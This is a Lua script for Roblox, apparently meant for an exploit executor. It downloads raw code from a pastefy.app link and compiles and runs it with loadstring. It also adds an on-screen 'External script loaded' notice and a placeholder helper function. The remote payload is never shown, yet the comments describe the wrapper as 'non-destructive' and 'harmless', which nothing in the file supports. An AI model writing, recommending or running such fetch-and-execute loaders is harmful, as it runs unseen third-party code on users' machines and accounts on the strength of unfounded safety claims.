-- Extended wrapper around the remote loadstring (slightly longer, non-destructive)
local url = "https://pastefy.app/64uTYG48/raw"

-- fetch and attempt to compile
local raw = game:HttpGet(url)
local fn, err = loadstring(raw)
if not fn then
    error("loadstring failed: " .. tostring(err))
end

-- run safely
local ok, ret = pcall(fn)
if not ok then
    warn("remote script error:", ret)
end

-- small on-screen notifier (shows for ~5s) — harmless UX feedback
pcall(function()
    local player = game.Players.LocalPlayer
    if player then
        local screen = Instance.new("ScreenGui")
        screen.Name = "ScriptNotifier"
        screen.ResetOnSpawn = false

        local label = Instance.new("TextLabel", screen)
        label.Size = UDim2.new(0, 300, 0, 40)
        label.Position = UDim2.new(0.5, -150, 0.05, 0)
        label.AnchorPoint = Vector2.new(0.5, 0)
        label.Text = "External script loaded at " .. os.date("%X")
        label.TextScaled = true
        label.BackgroundTransparency = 0.45
        label.BorderSizePixel = 0

        screen.Parent = player:WaitForChild("PlayerGui")
        delay(5, function()
            if screen and screen.Parent then screen:Destroy() end
        end)
    end
end)

-- tiny utility: safe wrapper for callbacks (prevents noisy errors)
local function safeWrap(fn)
    return function(...)
        local s, r = pcall(fn, ...)
        if not s then warn("safeWrap error:", r) end
        return r
    end
end

-- example usage of safeWrap (no-op placeholder)
local example = safeWrap(function() 
    -- put safe helper code here
    return true
end)
example()
